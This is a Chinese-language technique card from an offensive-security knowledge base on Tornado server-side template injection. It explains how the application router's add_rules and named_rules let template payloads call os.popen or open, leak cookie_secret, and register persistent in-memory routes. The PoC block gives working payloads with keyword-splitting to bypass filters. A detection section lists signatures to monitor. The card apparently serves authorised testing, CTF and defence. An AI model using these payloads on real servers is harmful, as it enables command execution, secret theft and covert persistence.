---
id: web-python-ssti-tornado-application-router-arbitrary-call-memshell
title: Tornado SSTI 滥用 handler.application：default_router.add_rules + named_rules.target 解析任意点号函数（os.popen/open），add_handlers 注册常驻路由
type: scenario
domain: web
path: web/python/ssti
technique: tornado-application-router-arbitrary-call
aliases:
- handler.application
- default_router.add_rules
- named_rules target
- Tornado 内存马
- Application.settings 泄露
- wildcard_router.add_rules
- add_transform
tags:
- python
- ssti
- tornado
- router
- arbitrary-call
- memshell
- persistence
- waf-bypass
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V755
  verified_at: '2026-11-14T12:31:02+08:00'
  notes: 已对照原文核对；default_router.add_rules + named_rules.target 调 os.popen/builtins.open 在 Tornado 6.5.2 本地复现成功，add_handlers 同步 wildcard_router 仅在配置 default_host 时生效（已修正）；原文无执行截图
---

## 一句话结论

Tornado 模板上下文中的 `handler.application` 暴露了正在运行的 `Application` 对象：在 SSTI 里调用 `default_router.add_rules([["123","os.po"+"pen","a","345"]])`，Tornado 的 `Rule` 会把字符串 target 通过 `import_object` 解析成 `os.popen` 并存入 `named_rules['345']`，再用 `named_rules['345'].target('/readflag').read()` 调用它读取文件/执行命令；`add_handlers`/`wildcard_router.add_rules` 还能向运行中的应用注册常驻路由，`Application.settings`/`handler.settings` 可泄露 `cookie_secret` 等配置。

## 原理

- **Application 暴露面**：Tornado 的 `render` 把 `handler` 与 `request` 放入模板命名空间，`handler.application` 即当前 `tornado.web.Application` 实例，持有 `default_router`、`wildcard_router`、`settings` 等。
- **add_rules 的字符串 target 解析**：`Application.default_router` 是 `_ApplicationRouter`（继承 `ReversibleRuleRouter`/`RuleRouter`，`named_rules` 字典由 `ReversibleRuleRouter.process_rule` 维护），`add_rules` 接受元组 `(pattern, target, target_kwargs, name)` 并构造 `Rule`。`Rule.__init__` 在 target 是字符串时执行 `import_object(target)`（`tornado.util.import_object`：按最后一个 `.` 拆成模块与属性并 `getattr`），所以 `"os.popen"` 被解析成函数对象 `os.popen`；`name` 参数进入 `named_rules` 字典。
- **调用任意单参函数**：规则本身不执行，但 `named_rules['345'].target` 就是解析后的函数对象；模板里直接 `target('/readflag')` 即调用 `os.popen('/readflag')`，返回管道对象，再 `.read()` 读取输出，结果作为表达式值渲染到页面。同理可用 `"builtins.open"` 让 `target('/flag')` 返回文件对象再 `.read()`，或 `subprocess.getoutput` 等单参函数。
- **过滤绕过**：把 `os.popen` 拆成 `"os.po"+"pen"` 规避关键字黑名单；利用的是 Python 的字符串拼接与 Tornado 路由的字符串 target 解析，不出现完整的 `os`/`popen` 字面量。该技巧需要模板允许引号、加号与括号（若括号被禁，见模板语句注入卡）。
- **常驻路由（内存马思路）**：`Application.add_handlers(host_pattern, handlers)` 会把新规则插入 `default_router`（应用配置了 `default_host` 时还会同步进 `wildcard_router`），`wildcard_router.add_rules` 直接追加规则；规则在进程生命周期内一直有效，可注册指向可控处理逻辑的路由，后续请求无需再经过模板注入即可触发（“内存马”）。`Application.add_transform` 追加一个 `OutputTransform` 子类，对之后所有响应做输出变换。注意：`add_handlers` 通常需要 `RequestHandler` 子类/规则列表，模板上下文里不一定能直接定义新类，实际落地常结合可导入的现有类或仅利用 target 调函数；`add_transform` 需要类对象而非字符串，难度更高。
- **配置泄露**：`{{handler.settings}}`/`{{handler.application.settings}}` 会输出应用设置（常见含 `cookie_secret`、`debug`、数据库连接等），可用于伪造 Tornado 签名 Cookie 或计算静态文件哈希。

## 触发条件

- 用户输入被当作 Tornado 模板源码渲染，且上下文含 `handler`/`request`（Tornado `render` 默认包含）。
- 模板过滤只拦关键字（如 `os`、`popen`），允许字符串拼接、方括号、引号与括号。
- 目标进程可导入 `os`/`builtins` 等标准模块（默认可用），且应用未重启（常驻路由在进程内有效）。
- 授权测试/CTF 环境。

## 利用步骤

1. 确认 SSTI 与上下文：`{{1+1}}` → 2，`{{handler.application}}`、`{{handler.settings}}` 可读。
2. 泄露配置：`{{handler.settings}}` 或 `{{handler.application.settings}}`，查找 `cookie_secret`、路径、调试开关等。
3. 注册规则并解析函数：`{{handler.application.default_router.add_rules([["123","os.po"+"pen","a","345"]])}}`。
4. 调用 target：`{{handler.application.default_router.named_rules['345'].target('/readflag').read()}}` 读取文件/执行命令。
5. 需要持久化时，用 `add_handlers`/`wildcard_router.add_rules` 注册指向可控处理逻辑的路由（需要可用的 handler/可调用对象；模板内无法定义类时改用现有类或 target 调函数），或 `add_transform` 注入输出变换。
6. 清理/验证：注册的规则会留在进程内；测试后按授权范围恢复或重启，避免遗留。

## PoC

```text
# 任意函数调用：Rule 字符串 target -> import_object("os.popen")
{{handler.application.default_router.add_rules([["123","os.po"+"pen","a","345"]])}}
{{handler.application.default_router.named_rules['345'].target('/readflag').read()}}

# 用 builtins.open 读文件
{{handler.application.default_router.add_rules([["124","builtins.o"+"pen","a","346"]])}}
{{handler.application.default_router.named_rules['346'].target('/flag').read()}}

# 配置泄露
{{handler.settings}}
{{handler.application.settings}}
```

说明：第一条指令只注册规则；第二条通过 `named_rules` 取出解析后的函数对象并调用。`target_kwargs` 传任意非空值即可（本例 `"a"`），不影响直接调用 `.target(...)`。原文未附执行截图，机制与 Tornado 路由源码一致，使用前建议在同版本本地验证。

## 变体与关联

- **任意单参函数**：`os.popen`、`builtins.open`、`subprocess.getoutput`、`os.system`（无回显需另找通道）等；`named_rules` 的键名可自定义，多个规则可并存。
- **持久化/内存马**：`Application.add_handlers`、`wildcard_router.add_rules`、`add_transform`；规则和 transform 在进程内常驻，属于应用级持久化，重启才消失。
- **配置泄露利用**：`handler.settings`/`application.settings` 拿到 `cookie_secret` 后可伪造 Tornado 的 `set_secure_cookie` 签名；若应用使用基于 `cookie_secret` 的静态文件哈希，还可计算文件访问签名。
- **Tornado 基础注入**：`{% import os %}{{ os.system(...) }}` 见 [[web-python-ssti-tornado-import-os-system-rce]]。
- **取参与回显**：`handler.get_argument`/`connection.write` 等见 [[web-python-ssti-tornado-handler-request-bypass-echo]]。
- **模板语句注入**：`_tt_utf8 = eval` 见 [[web-python-ssti-tornado-template-statement-injection-tt-utf8]]。
- **边界**：模板上下文未暴露 `handler` 时不可用；`add_handlers` 对 handler 类型有要求；`add_transform` 需要类对象；不同 Tornado 版本的 `Rule`/`named_rules` 细节可能变化。

## 检测与防御

- **代码层**：禁止用户输入进入模板源码；模板固定；升级 Tornado 并审计 `render_string` 入口；不要把 `handler`/`application` 传入非必要模板上下文（但 Tornado 默认会带，根治仍是禁止模板注入）。
- **WAF/检测**：监控模板参数中的 `handler.application`、`default_router`、`add_rules`、`named_rules`、`wildcard_router`、`add_handlers`、`add_transform`、`settings` 等特征；关注 `"os.po"+"pen"` 这类关键字拆分。
- **运行时**：以最小权限运行；限制出网与敏感文件读取；对路由表/响应变换的运行时变更做完整性监控；怀疑内存马时重启进程并审计启动项/模板入口。
- **测试侧提醒**：本卡为授权环境/CTF 方法，注册的规则会改变运行中应用的行为，测试后需恢复。
